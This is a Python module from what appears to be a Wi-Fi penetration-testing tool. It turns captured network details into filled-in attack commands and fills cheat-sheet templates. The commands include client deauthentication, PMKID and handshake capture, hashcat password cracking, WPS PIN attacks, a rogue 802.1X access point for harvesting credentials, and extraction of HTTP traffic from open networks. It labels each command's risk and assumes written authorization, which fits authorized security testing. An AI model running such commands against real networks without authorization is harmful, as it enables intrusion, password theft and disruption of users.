"""Turn an analysed case into ready-to-run commands and a filled-in cheatsheet.

Two things a tester otherwise does by hand after every capture:

1. Rewrite the generic command from a walkthrough with the BSSID, channel and
   client the capture actually contained. :func:`build_commands` emits those with
   the values already substituted, each tagged passive / active / intrusive so the
   risky ones are not run by accident.
2. Fill the ``<BSSID>``/``<CH>``/``<iface>`` placeholders of a lab cheat sheet.
   :func:`fill_template` substitutes only what the capture proves and reports the
   rest as still missing instead of guessing.

Nothing here executes anything: it produces text. Commands that transmit are
labelled ``active`` and assume the engagement's written authorization.
"""

from __future__ import annotations

import re
import shlex
from dataclasses import asdict, dataclass, field
from typing import Any

PASSIVE = "passive"
ACTIVE = "active"
INTRUSIVE = "intrusive"


@dataclass
class Target:
    """The AP a playbook is built for."""

    bssid: str
    ssid: str = ""
    channel: int | None = None
    encryption: str = "unknown"
    clients: list[str] = field(default_factory=list)
    handshake: bool = False
    pmkid: bool = False
    wps: bool = False
    pmf: bool = False
    transition: bool = False
    hidden: bool = False
    sources: list[str] = field(default_factory=list)

    @property
    def has_material(self) -> bool:
        return self.handshake or self.pmkid

    @property
    def label(self) -> str:
        name = self.ssid or "<hidden>"
        return f"{name} ({self.bssid})"

    def to_dict(self) -> dict[str, Any]:
        return asdict(self)


@dataclass
class PlannedCommand:
    """One suggested command."""

    tool: str
    purpose: str
    command: str
    risk: str = PASSIVE
    requires_monitor: bool = False
    requires_root: bool = True
    note: str = ""

    def to_dict(self) -> dict[str, Any]:
        return asdict(self)


def _slug(text: str, fallback: str = "target") -> str:
    slug = re.sub(r"[^A-Za-z0-9._-]+", "-", text).strip("-")
    return slug or fallback


def _quote(value: str) -> str:
    """Shell-quote only when the value needs it (SSIDs with spaces)."""
    return shlex.quote(value)


def build_commands(
    target: Target,
    *,
    iface: str = "wlan0mon",
    pcap: str | None = None,
    csv_path: str | None = None,
    wordlist: str = "/usr/share/wordlists/rockyou.txt",
    out_prefix: str | None = None,
    capture_locked: bool = False,
) -> list[PlannedCommand]:
    """Build the command plan for one target."""
    out = out_prefix or _slug(target.ssid)
    ch = target.channel
    ch_flag = f"-c {ch} " if ch else ""
    enc = (target.encryption or "unknown").lower()
    cmds: list[PlannedCommand] = []

    # --- capture / focus -------------------------------------------------
    if capture_locked:
        cmds.append(
            PlannedCommand(
                tool="airodump-ng",
                purpose="Widen the sweep: this capture only covered one channel",
                command=f"sudo airodump-ng --band abg -w {out}-wide {iface}",
                risk=PASSIVE,
                requires_monitor=True,
                note="abg = 2.4 + 5 + 6 GHz hopping; add --wps if WPS matters.",
            )
        )
    if ch:
        cmds.append(
            PlannedCommand(
                tool="airodump-ng",
                purpose=f"Park on channel {ch} and watch only this BSSID",
                command=(
                    f"sudo airodump-ng {ch_flag}--bssid {target.bssid} "
                    f"-w {out} {iface}"
                ),
                risk=PASSIVE,
                requires_monitor=True,
                note="Channel hopping loses the handshake; locking is what makes capture reliable.",
            )
        )
        cmds.append(
            PlannedCommand(
                tool="iw",
                purpose="Set the adapter's channel explicitly (before hcxdumptool/reaver)",
                command=f"sudo iw dev {iface} set channel {ch}",
                risk=PASSIVE,
                requires_monitor=True,
                note="Not all drivers honour this on monitor interfaces; verify with `iw dev`.",
            )
        )

    # --- material already in hand ---------------------------------------
    if pcap:
        cmds.append(
            PlannedCommand(
                tool="hcxpcapngtool",
                purpose="Convert the capture to hashcat's 22000 format",
                command=f"hcxpcapngtool -o {out}.hc22000 {_quote(pcap)}",
                risk=PASSIVE,
                requires_root=False,
                note="Keeps every handshake/PMKID in the file; check the summary line.",
            )
        )
    if target.has_material:
        source = f"{out}.hc22000"
        cmds.append(
            PlannedCommand(
                tool="hashcat",
                purpose="Crack the captured PMKID/handshake offline",
                command=f"hashcat -m 22000 {source} {wordlist}",
                risk=PASSIVE,
                requires_root=False,
                note="Offline only; no traffic to the AP. Add -r rules for mangled passwords.",
            )
        )
        if pcap and target.ssid:
            cmds.append(
                PlannedCommand(
                    tool="airdecap-ng",
                    purpose="Decrypt the capture once the PSK is known",
                    command=(
                        f"airdecap-ng -e {_quote(target.ssid)} -p '<PSK>' {_quote(pcap)}"
                    ),
                    risk=PASSIVE,
                    requires_root=False,
                    note="Produces <cap>-dec.cap with the plaintext 802.11 payloads.",
                )
            )

    # --- need material ---------------------------------------------------
    if not target.has_material and enc in ("wpa2", "wpa", "wpa2/wpa3", "wpa3"):
        cmds.append(
            PlannedCommand(
                tool="hcxdumptool",
                purpose="Request a PMKID directly from the AP (no client needed)",
                command=(
                    f"sudo hcxdumptool -i {iface} -w {out}-pmkid.pcapng "
                    f"--filterlist_ap={target.bssid} --filtermode=2 --enable_status=1"
                ),
                risk=ACTIVE if target.pmf else INTRUSIVE,
                requires_monitor=True,
                note=(
                    "Some APs return no PMKID; fall back to a deauth-driven handshake. "
                    + ("PMF is advertised, so plain deauth may be ignored." if target.pmf else "")
                ).strip(),
            )
        )
        if target.clients:
            client = target.clients[0]
            cmds.append(
                PlannedCommand(
                    tool="aireplay-ng",
                    purpose="Force one client to re-associate so M1-M4 can be captured",
                    command=(
                        f"sudo aireplay-ng --deauth 5 -a {target.bssid} "
                        f"-c {client} {iface}"
                    ),
                    risk=INTRUSIVE,
                    requires_monitor=True,
                    note=(
                        f"Targets only {client}, 5 frames, not a broadcast flood. "
                        "Run the airodump capture first and re-check the handshake counter."
                    ),
                )
            )
        else:
            cmds.append(
                PlannedCommand(
                    tool="aireplay-ng",
                    purpose="No associated client seen: wait for one before deauth",
                    command=f"sudo airodump-ng {ch_flag}--bssid {target.bssid} {iface}",
                    risk=PASSIVE,
                    requires_monitor=True,
                    note="A deauth needs a victim; a broadcast deauth is out of scope here.",
                )
            )

    # --- WEP -------------------------------------------------------------
    if enc == "wep":
        cmds.append(
            PlannedCommand(
                tool="aireplay-ng",
                purpose="WEP: generate ARP traffic to harvest IVs",
                command=(
                    f"sudo aireplay-ng --arpreplay -b {target.bssid} -h <your_mac> {iface}"
                ),
                risk=INTRUSIVE,
                requires_monitor=True,
                note="Pair with `airodump-ng -w wep -c <ch>`; WEP falls to IV collection.",
            )
        )
        cmds.append(
            PlannedCommand(
                tool="aircrack-ng",
                purpose="Recover the WEP key from collected IVs",
                command=f"aircrack-ng -b {target.bssid} wep-01.cap",
                risk=PASSIVE,
                requires_root=False,
            )
        )

    # --- WPS -------------------------------------------------------------
    if target.wps and ch:
        cmds.append(
            PlannedCommand(
                tool="wash",
                purpose="Confirm WPS state and lockout before attacking",
                command=f"sudo wash -i {iface} -c {ch}",
                risk=PASSIVE,
                requires_monitor=True,
            )
        )
        cmds.append(
            PlannedCommand(
                tool="reaver",
                purpose="WPS PIN attack (only if wash shows WPS unlocked)",
                command=f"sudo reaver -i {iface} -b {target.bssid} -c {ch} -vv",
                risk=INTRUSIVE,
                requires_monitor=True,
                note="Lockout can brick the AP's WPS for hours; confirm the rules of engagement.",
            )
        )

    # --- WPA3 / transition ----------------------------------------------
    if enc == "wpa3" and not target.transition:
        cmds.append(
            PlannedCommand(
                tool="(no offline path)",
                purpose="WPA3-SAE only: no handshake is crackable offline",
                command="# SAE-only: test online guessing or client-side, not hashcat",
                risk=PASSIVE,
                requires_root=False,
                note="A transition-mode BSSID would expose WPA2; this one does not advertise it.",
            )
        )
    if target.transition:
        cmds.append(
            PlannedCommand(
                tool="hcxdumptool",
                purpose="Transition mode: capture a WPA2 handshake from a downgraded client",
                command=(
                    f"sudo hcxdumptool -i {iface} -w {out}-trans.pcapng "
                    f"--filterlist_ap={target.bssid} --filtermode=2"
                ),
                risk=INTRUSIVE,
                requires_monitor=True,
                note="Only succeeds if a client actually falls back to WPA2-PSK.",
            )
        )

    # --- enterprise ------------------------------------------------------
    if enc == "enterprise":
        cmds.append(
            PlannedCommand(
                tool="eaphammer",
                purpose="Rogue 802.1X AP to test whether clients validate the RADIUS cert",
                command=(
                    f"sudo eaphammer -i {iface} --bssid {target.bssid} "
                    f"--essid {_quote(target.ssid)} --channel {ch or 6} "
                    "--auth wpa-eap --captive-portal"
                ),
                risk=INTRUSIVE,
                requires_monitor=True,
                note="Needs a real certificate workflow; captures MSCHAPv2 for offline cracking.",
            )
        )

    # --- open ------------------------------------------------------------
    if enc == "open":
        if pcap:
            cmds.append(
                PlannedCommand(
                    tool="tshark",
                    purpose="List HTTP requests and cookies from the open network",
                    command=(
                        f"tshark -r {_quote(pcap)} -Y http.request "
                        "-T fields -e http.host -e http.request.uri"
                    ),
                    risk=PASSIVE,
                    requires_root=False,
                )
            )
        cmds.append(
            PlannedCommand(
                tool="tcpdump",
                purpose="Capture client traffic on the open SSID",
                command=f"sudo tcpdump -i {iface} -w {out}-open.pcap",
                risk=PASSIVE,
                requires_monitor=True,
            )
        )

    # --- hidden SSID -----------------------------------------------------
    if target.hidden and target.clients:
        cmds.append(
            PlannedCommand(
                tool="aireplay-ng",
                purpose="Reveal a hidden SSID from a client's probe response",
                command=(
                    f"sudo aireplay-ng --deauth 3 -a {target.bssid} -c {target.clients[0]} {iface}"
                ),
                risk=INTRUSIVE,
                requires_monitor=True,
                note="Watch the same channel; the client re-probes with the real SSID.",
            )
        )

    if csv_path:
        cmds.append(
            PlannedCommand(
                tool="airwarden",
                purpose="Re-ingest the updated airodump CSV with iw enrichment",
                command=f"airwarden scan ingest --csv {_quote(csv_path)}",
                risk=PASSIVE,
                requires_root=False,
            )
        )
    return cmds


# ---------------------------------------------------------------------------
# cheat-sheet filling
# ---------------------------------------------------------------------------

PLACEHOLDER_RE = re.compile(r"<([A-Za-z_][A-Za-z0-9_]*)>|\{\{([A-Za-z_][A-Za-z0-9_]*)\}\}")

#: Tags left over from HTML/Markdown pasted into a cheat sheet. They match the
#: placeholder pattern but are not values anyone has to fill in.
_NOT_PLACEHOLDERS = frozenset(
    {
        "a", "b", "br", "code", "div", "em", "h1", "h2", "h3", "h4", "h5", "h6",
        "hr", "i", "img", "li", "ol", "p", "pre", "span", "strong", "table", "td",
        "th", "tr", "ul",
    }
)

#: Every alias maps to one canonical key; matching is case-insensitive.
ALIASES: dict[str, str] = {
    "ch": "channel",
    "chan": "channel",
    "channel": "channel",
    "bssid": "bssid",
    "ap_mac": "bssid",
    "ap_bssid": "bssid",
    "target_bssid": "bssid",
    "bssid_ap": "bssid",
    "ssid": "ssid",
    "essid": "ssid",
    "ssid_target": "ssid",
    "target_ssid": "ssid",
    "bssid_legit": "bssid",
    "bssid_target": "bssid",
    # `<MAC>` is ambiguous in most cheat sheets (own adapter in one line, target
    # client in the next), so it is deliberately NOT mapped to a captured client.
    "client": "client",
    "client_mac": "client",
    "station": "client",
    "other_client": "client2",
    "client2": "client2",
    "your_mac": "my_mac",
    "my_mac": "my_mac",
    "iface": "iface",
    "interface": "iface",
    "mon_iface": "iface",
    "wlan": "iface",
    "file": "pcap",
    "cap": "pcap",
    "pcap": "pcap",
    "capture": "pcap",
    "csv": "csv",
    "bssid_file": "bssid_file",
    "bssids_file": "bssid_file",
}


@dataclass
class FillResult:
    """Outcome of filling a template."""

    text: str
    filled: dict[str, str] = field(default_factory=dict)
    missing: list[str] = field(default_factory=list)
    counts: dict[str, int] = field(default_factory=dict)

    @property
    def complete(self) -> bool:
        return not self.missing


def build_values(
    target: Target | None,
    *,
    iface: str = "wlan0mon",
    pcap: str | None = None,
    csv_path: str | None = None,
    bssid_file: str | None = None,
    extra: dict[str, str] | None = None,
) -> dict[str, str]:
    """Canonical substitution values for a target (only facts we actually have)."""
    values: dict[str, str] = {"iface": iface}
    if pcap:
        values["pcap"] = pcap
    if csv_path:
        values["csv"] = csv_path
    if bssid_file:
        values["bssid_file"] = bssid_file
    if target is not None:
        values["bssid"] = target.bssid
        if target.ssid:
            values["ssid"] = target.ssid
        if target.channel:
            values["channel"] = str(target.channel)
        if target.clients:
            values["client"] = target.clients[0]
        if len(target.clients) > 1:
            values["client2"] = target.clients[1]
    if extra:
        values.update({k.lower(): v for k, v in extra.items() if v})
    return values


def canonical_of(placeholder: str) -> str:
    """Map a literal placeholder (``<CH>``) to its canonical key (``channel``)."""
    raw = placeholder.strip("<>{} ").lower()
    return ALIASES.get(raw, raw)


def fill_template(text: str, values: dict[str, str]) -> FillResult:
    """Replace ``<KEY>`` / ``{{KEY}}`` placeholders with known values only.

    Unknown placeholders are left untouched and reported, so the result is honest
    about what still needs a human (a challenge/response, gateway IP, etc.).
    """
    resolved = {ALIASES.get(k.lower(), k.lower()): v for k, v in values.items() if v}
    counts: dict[str, int] = {}
    missing: set[str] = set()

    def repl(match: re.Match[str]) -> str:
        raw_key = match.group(1) or match.group(2)
        needle = match.group(0)
        canonical = ALIASES.get(raw_key.lower(), raw_key.lower())
        if canonical in resolved:
            counts[needle] = counts.get(needle, 0) + 1
            return resolved[canonical]
        if raw_key.lower() not in _NOT_PLACEHOLDERS:
            missing.add(needle)
        return needle

    filled_text = PLACEHOLDER_RE.sub(repl, text)
    used = {needle: resolved[canonical_of(needle)] for needle in counts}
    return FillResult(
        text=filled_text,
        filled=used,
        missing=sorted(missing),
        counts=counts,
    )
